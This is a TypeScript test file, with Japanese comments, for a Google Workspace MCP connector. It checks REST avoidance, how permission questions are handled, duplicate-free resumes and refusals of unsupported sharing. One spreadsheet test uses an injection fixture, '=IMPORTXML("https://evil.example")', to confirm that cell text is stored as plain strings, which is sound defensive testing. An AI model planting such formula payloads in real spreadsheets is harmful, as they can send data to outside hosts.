/**
 * @file ドライブ・文書・表・スライドの MCP 版の確かめ（仕様書 第14.3.6.5節・第14.3.6.6節、ADR-0199）。
 *
 * 見張ること: REST に 1 回も届かない・Google の問いが受け流されない・続きから行っても二重に作らない・
 * 文字を式として書かない・MCP に無いことは、わけを添えて断る。
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  BUILTIN_TOOLS, ConnectorUnavailableError, GoogleAgentRoutes, GoogleAgentRoutingConnector, GoogleMcpConnector, GoogleQuestionError, InMemorySlideDeckStore,
  InMemorySlideThemeStore, MockWorkspaceConnector, SlideDeckService, SlideThemeService, rememberForResume, withGoogleInvocation, withoutGoogleQuestions,
  type GoogleInvocation, type ToolContext, type WorkspaceConnector,
} from '../src/index.js';
import { fieldPaths } from '../src/connectors/google/mcp-files.js';
import { fakeGoogle, ok, question, type FakeReply, type SeenCall } from './google-agent-fake.js';

const P = { tenantId: 't', userId: 'u' };
const refused = (re: RegExp) => (e: unknown) => e instanceof ConnectorUnavailableError && e.kind === 'not-implemented' && re.test(e.message);
const b64 = (s: string) => Buffer.from(s).toString('base64');
const DOC = 'application/vnd.google-apps.document';
const SHEET = 'application/vnd.google-apps.spreadsheet';
const FOLDER = 'application/vnd.google-apps.folder';

interface File { id: string; title: string; mimeType: string; modifiedTime: string; trashed: boolean; viewUrl: string; fileSize?: number }

/** 覚える Google。`ask` が真を返した要求には、答えが付くまで問いを返す。 */
function drive(ask: (c: SeenCall) => boolean = () => false, more: (c: SeenCall) => FakeReply | null = () => null) {
  const files = new Map<string, File>();
  let n = 0;
  const put = (title: string, mimeType: string, id = `F${++n}`): File => {
    const f = { id, title, mimeType, modifiedTime: '2027-01-20T00:00:00Z', trashed: false, viewUrl: `https://drive.example/${id}` };
    files.set(id, f);
    return f;
  };
  const gone: FakeReply = { result: { isError: true, content: [{ type: 'text', text: 'File not found' }], _meta: { 'google.com/error': { code: 404 } } } };
  const g = fakeGoogle((c) => {
    if (ask(c) && !c.choice) return question();
    const extra = more(c);
    if (extra) return extra;
    const a = c.args as Record<string, any>;
    const f = files.get(String(a['fileId'] ?? a['documentId'] ?? a['spreadsheetId'] ?? a['presentationId'] ?? ''));
    switch (c.tool) {
      case 'search_files': return ok({ files: [...files.values()].filter((x) => !x.trashed) });
      case 'create_file': return ok({ ...put(a['title'], a['contentMimeType'] === 'text/html' ? DOC : a['contentMimeType']) });
      case 'get_file_permissions': return ok({ permissions: [{ id: '1', type: 'user', emailAddress: 'U@x.example', role: 'owner' }, { id: '2', type: 'domain', displayName: 'x.example', role: 'reader' }] });
      default:
    }
    if (!f) return gone;
    switch (c.tool) {
      case 'get_file_metadata': return ok({ ...f });
      case 'copy_file': return ok({ ...put(a['title'], f.mimeType) });
      case 'update_file': if (a['title']) f.title = a['title']; return ok({ ...f });
      case 'trash_file': f.trashed = true; return ok({});
      case 'read_doc': return ok({ content: { body: { content: [{ startIndex: 1, endIndex: 30, paragraph: { elements: [{ textRun: { content: '前の本文\n' } }] } }] } } });
      case 'get_spreadsheet': return ok({ content: { sheets: [{ properties: { sheetId: 7, title: 'Sheet1', gridProperties: { rowCount: 2, columnCount: 1 } } }] } });
      default: return ok({});
    }
  });
  return { ...g, files, put, c: new GoogleMcpConnector(g.client), of: (tool: string) => g.calls.filter((x) => x.tool === tool) };
}

/** 問いが返ったら答えて、続きから行う。 */
async function answering<T>(fn: () => Promise<T>): Promise<{ out: T; asked: number }> {
  let inv: GoogleInvocation = { done: [] };
  for (let asked = 0; ; asked++) {
    assert.ok(asked < 5, '問いがくり返す');
    try {
      return { out: await withGoogleInvocation(inv, fn), asked };
    } catch (err) {
      if (!(err instanceof GoogleQuestionError)) throw err;
      const q = err.question;
      // 預けて取り出すと、JSON を通る
      inv = JSON.parse(JSON.stringify({ done: q.done, answer: { hash: q.hash, requestState: q.requestState, choice: 'ALLOW_ONCE' } })) as GoogleInvocation;
    }
  }
}

test('REST の項目の書き方を、MCP の道の並びに開く', () => {
  assert.deepEqual(fieldPaths('sheets(properties(sheetId,title)),spreadsheetUrl'), ['sheets.properties.sheetId', 'sheets.properties.title', 'spreadsheetUrl']);
  assert.deepEqual(fieldPaths('pageSize,slides(objectId,a(b,c))'), ['pageSize', 'slides.objectId', 'slides.a.b', 'slides.a.c']);
});

test('ドライブ: 探す・読む・置く・共有。ごみ箱のものと無いものは null', async () => {
  const d = drive(() => false, (c) => (c.tool === 'read_file_content' ? ok({ fileContent: '中身' }) : c.tool === 'download_file_content' ? ok({ content: b64('\uFEFFa,b') }) : null));
  const doc = d.put('企画', DOC);
  const csv = d.put('表', 'text/csv');
  assert.deepEqual((await d.c.drive.search(P, { query: "社長's" })).map((f) => [f.id, f.name, f.kind, f.url]), [[doc.id, '企画', 'document', doc.viewUrl], [csv.id, '表', 'other', csv.viewUrl]]);
  assert.equal(d.calls[0]!.args['query'], "trashed = false and title contains '社長\\'s'");
  assert.equal((await d.c.drive.read(P, doc.id))!.text, '中身');
  assert.equal((await d.c.drive.read(P, csv.id))!.text, 'a,b');
  const up = await d.c.drive.upload(P, { name: 'x.csv', mimeType: 'text/csv', bytes: new TextEncoder().encode('1'), parentId: null });
  assert.equal(up.name, 'x.csv');
  assert.deepEqual([d.of('create_file')[0]!.args['disableConversionToGoogleType'], d.of('create_file')[0]!.args['base64Content']], [true, b64('1')], '表に変えない');
  await assert.rejects(d.c.drive.upload(P, { name: 'x', mimeType: 'audio/mpeg', bytes: new Uint8Array(26 * 1024 * 1024), parentId: null }), refused(/25 MB/));
  assert.deepEqual(await d.c.drive.share(P, { fileId: doc.id, emails: ['a@x.example', ' '], role: 'reader' }), { fileId: doc.id, sharedWith: ['a@x.example'] });
  assert.deepEqual(d.of('share_file').map((c) => c.args), [{ fileId: doc.id, emailAddress: 'a@x.example', role: 'reader' }]);
  assert.deepEqual((await d.c.drive.permissions(P, doc.id))!.map((x) => [x.type, x.email, x.domain]), [['user', 'u@x.example', null], ['domain', null, 'x.example']]);
  assert.equal(await d.c.drive.trash(P, doc.id), true);
  assert.deepEqual([await d.c.drive.get(P, doc.id), await d.c.drive.read(P, doc.id), await d.c.drive.download(P, 'NONE')], [null, null, null]);
});

test('ドライブ: MCP に無いことは、REST で行わず、わけと代わりのやり方を添えて断る', async () => {
  const d = drive();
  const f = d.put('会議', 'audio/mpeg');
  f.fileSize = 60 * 1024 * 1024;
  await assert.rejects(d.c.drive.shareWithDomain(P, { fileId: f.id, domain: 'x.example' }), refused(/会社の全員への共有.*Google ドライブの「共有」/));
  await assert.rejects(d.c.drive.unshare(P, { fileId: f.id, emails: [], domain: 'x.example' }), refused(/共有の取りやめ/));
  await assert.rejects(d.c.slides.share(P, f.id, 'x.example'), refused(/会社の全員への共有/));
  await assert.rejects(d.c.slides.share(P, f.id, null), refused(/共有の取りやめ/));
  await assert.rejects(d.c.drive.download(P, f.id), refused(/録音.*直接渡して/));
  assert.equal(d.calls.filter((c) => /share|create|update/.test(c.tool)).length, 0);
});

test('文書: HTML から作り、直すときは本文を書き直す。見つからなければ null', async () => {
  const d = drive();
  const made = await d.c.docs.create(P, { title: '案内', body: '# 見出し\n本文', folderId: null });
  assert.equal(made.kind, 'document');
  const args = d.of('create_file')[0]!.args;
  assert.deepEqual([args['contentMimeType'], args['title']], ['text/html', '案内']);
  assert.match(String(args['textContent']), /見出し/);
  const again = await d.c.docs.replace(P, { documentId: made.id, title: '新しい案内', body: '直した本文' });
  assert.equal(again!.id, made.id);
  const reqs = d.of('update_doc').flatMap((c) => c.args['requests'] as Record<string, any>[]);
  assert.ok(reqs.some((r) => r['deleteContentRange']), '前の本文を消す');
  assert.ok(JSON.stringify(reqs).includes('直した本文'));
  assert.equal(d.files.get(made.id)!.title, '新しい案内');
  assert.equal(await d.c.docs.replace(P, { documentId: 'NONE', title: 'x', body: 'y' }), null);
  assert.equal(d.files.size, 1);
});

test('表: 文字は式として書かない。足りない行と列は先に広げ、行を足すのもセルとして足す', async () => {
  const d = drive();
  const made = await d.c.sheets.create(P, { title: '一覧', columns: ['名前', '金額'], rows: [['=IMPORTXML("https://evil.example")', '+1'], ['b', '2'], ['c', '']], folderId: null });
  assert.equal(made.kind, 'spreadsheet');
  const reqs = d.of('update_spreadsheet').flatMap((c) => c.args['requests'] as Record<string, any>[]);
  const grid = reqs.findIndex((r) => r['updateSheetProperties']?.properties?.gridProperties?.rowCount === 4);
  const write = reqs.findIndex((r) => r['updateCells']?.rows);
  assert.ok(grid >= 0 && grid < write, '先に広げる');
  assert.equal(reqs[grid]!['updateSheetProperties'].properties.gridProperties.columnCount, 2);
  assert.deepEqual(reqs[write]!['updateCells'].start, { sheetId: 7, rowIndex: 0, columnIndex: 0 });
  assert.ok(!JSON.stringify(reqs).includes('formulaValue'));
  assert.deepEqual(reqs[write]!['updateCells'].rows[1].values[0], { userEnteredValue: { stringValue: '=IMPORTXML("https://evil.example")' } });
  await d.c.sheets.append(P, { spreadsheetId: made.id, rows: [['=1+1']] });
  const added = (d.of('update_spreadsheet').at(-1)!.args['requests'] as Record<string, any>[])[0]!['appendCells'];
  assert.deepEqual([added.sheetId, added.rows[0].values[0]], [7, { userEnteredValue: { stringValue: '=1+1' } }]);
});

test('スライド: 作るときの問いのあと、続きから行っても、ファイルは 1 つのまま', async () => {
  const plan = { title: '提案', slides: [{ layout: 'BULLET' as const, title: '要点', body: '1 つ目' }] };
  const d = drive((c) => c.tool === 'update_presentation', (c) => (c.tool === 'read_presentation'
    ? ok({ content: { pageSize: { width: { magnitude: 9144000, unit: 'EMU' }, height: { magnitude: 5143500, unit: 'EMU' } }, slides: [{ objectId: 'p' }] } }) : null));
  const { out, asked } = await answering(() => d.c.slides.createPresentation(P, { title: '提案', plan, template: null }));
  assert.ok(asked >= 1);
  assert.equal(d.of('create_file').length, 1, '作り直さない');
  assert.equal(d.of('trash_file').length, 0, '問いのときは、作りかけを捨てない');
  assert.equal(out.presentationId, 'F1');
});

test('問いは、道具が失敗を受け流しても消えない。なくてもよいものだけは、問いを出さずに断る', async () => {
  const d = drive((c) => c.tool === 'share_file');
  const f = d.put('x', DOC);
  const share = () => d.c.drive.share(P, { fileId: f.id, emails: ['a@out.example'], role: 'reader' });
  await assert.rejects(withGoogleInvocation({ done: [] }, async () => { await share().catch(() => null); return 'できました'; }), GoogleQuestionError);
  let told = 0;
  const quiet = await withGoogleInvocation({ done: [] }, async () => withoutGoogleQuestions(share, () => { told++; }).catch((e: Error) => e.message));
  assert.match(String(quiet), /行いませんでした/);
  assert.equal(told, 1);
});

test('M2Office の中を読むところも、続きでは前と同じ答えを返す（フォルダを二重に作らない）', async () => {
  const d = drive((c) => c.tool === 'create_file' && c.args['title'] === '子');
  const known = new Map<string, string>();
  const ensure = async (key: string, name: string, parentId: string | null) => {
    const id = await rememberForResume(key, async () => known.get(key) ?? null);
    if (id && await d.c.drive.get(P, id)) return id;
    const made = await d.c.drive.createFolder(P, { name, parentId });
    known.set(key, made.id);
    return made.id;
  };
  const { asked } = await answering(async () => ensure('child', '子', await ensure('root', '親', null)));
  assert.equal(asked, 1);
  assert.deepEqual([...d.files.values()].map((f) => [f.title, f.mimeType]), [['親', FOLDER], ['子', FOLDER]]);
});

/** 道具を、`mcp` の会社として動かす一式。REST に届いたら控える。 */
async function office(d: ReturnType<typeof drive>) {
  await d.store.saveLink({ tenantId: 't', state: 'mcp', checks: {}, checkedAt: null, switchedBy: null, switchedAt: null });
  const rest = new MockWorkspaceConnector();
  const restCalls: string[] = [];
  for (const s of ['drive', 'docs', 'sheets', 'slides'] as const) {
    (rest as unknown as Record<string, object>)[s] = new Proxy(rest[s] as object, { get: (t, op: string) => {
      const f = (t as Record<string, unknown>)[op];
      return typeof f === 'function' ? (...a: unknown[]) => { restCalls.push(`${s}.${op}`); return (f as (...x: unknown[]) => unknown).apply(t, a); } : f;
    } });
  }
  (rest as unknown as { sourceFor: () => string }).sourceFor = () => 'google';
  const routes = new GoogleAgentRoutes({ store: d.store, deployment: 'cloud', now: () => Date.parse('2027-01-20T00:00:00+09:00') });
  const connector = new GoogleAgentRoutingConnector(rest as unknown as WorkspaceConnector, d.c, routes);
  const artifacts: { title: string }[] = [];
  const repo = {
    createArtifact: async (a: { title: string }) => { artifacts.push(a); }, findTenantById: async () => ({ id: 't', workspaceDomain: 'x.example' }),
    findUserById: async (_t: string, id: string) => ({ id, email: `${id}@x.example`, displayName: id }),
    getTenantSettings: async () => ({ slides: { templates: [], defaultDesign: null, defaultDocTemplate: null, defaultSheetTemplate: null }, company: { legalName: '見本', shortName: '' } }),
  };
  const decks = new SlideDeckService({ store: new InMemorySlideDeckStore(), repo: repo as never, connector });
  const themes = new SlideThemeService({ store: new InMemorySlideThemeStore(), connector });
  const ctx: ToolContext = { tenantId: 't', userId: 'u', runId: 'r', compartment: null, repo: repo as never, connector, files: {} as never, slideDecks: decks, slideThemes: themes };
  const run = (name: string, args: Record<string, unknown>) => BUILTIN_TOOLS.find((t) => t.name === name)!.invoke(args, ctx) as Promise<Record<string, any>>;
  return { run, decks, artifacts, restCalls };
}

test('docs.draft・sheets.draft・drive の道具は、REST に 1 回も届かない。問いのあとも成果物は 1 つ', async () => {
  const d = drive((c) => c.tool === 'create_file' || c.tool === 'update_doc');
  const s = await office(d);
  const doc = await answering(() => s.run('docs.draft', { title: '案内', body: '本文' }));
  assert.equal(doc.asked, 1);
  assert.deepEqual([doc.out['documentId'], s.artifacts.length, d.files.size], ['F1', 1, 1]);
  const fixed = await answering(() => s.run('docs.draft', { title: '案内', body: '直した', draftId: doc.out['draftId'] }));
  assert.ok(fixed.asked >= 1);
  assert.deepEqual([fixed.out['documentId'], fixed.out['rebuilt'], d.files.size], ['F1', true, 1]);
  await answering(() => s.run('sheets.draft', { title: '一覧', columns: ['a'], rows: [['1']] }));
  assert.equal(d.files.size, 2);
  await answering(() => s.run('drive.search', { query: '' }));
  assert.deepEqual(s.restCalls, []);
});

test('会社で共有する道具は、AI からは行えないことと代わりのやり方を返し、業務を失敗にしない', async () => {
  const d = drive();
  const s = await office(d);
  const f = d.put('企画', DOC);
  const res = await s.run('drive.share_company', { fileId: f.id });
  assert.deepEqual([res['shared'], res['available']], [false, false]);
  assert.match(res['reason'], /会社の全員への共有は、AI からは行えません/);
  const doc = await s.run('docs.draft', { title: '案内', body: '本文' });
  const shared = await s.decks.share(P, doc['draftId'], 'company');
  assert.match((shared as { error: string }).error, /Google ドライブの「共有」/);
  assert.equal((await s.decks.store.get('t', doc['draftId']))!.sharing, 'private', '共有したことにしない');
});

test('会社で共有した文書のテンプレートを変えたとき、共有を引き継げなければ「自分だけ」とし、前のファイルを残す', async () => {
  const d = drive();
  const s = await office(d);
  const doc = await s.run('docs.draft', { title: '案内', body: '本文' });
  const cur = (await s.decks.store.get('t', doc['draftId']))!;
  await s.decks.store.save({ ...cur, sharing: 'company', theme: 'old-theme' });
  const next = await s.run('docs.draft', { title: '案内', body: '直した', draftId: doc['draftId'], template: '標準' });
  assert.notEqual(next['documentId'], doc['documentId']);
  assert.equal(next['sharing'], '自分だけ');
  assert.equal(d.files.get(doc['documentId'])!.trashed, false);
  assert.ok((next['warnings'] as string[]).some((w) => w.includes('前のファイルはドライブに残っています')));
});
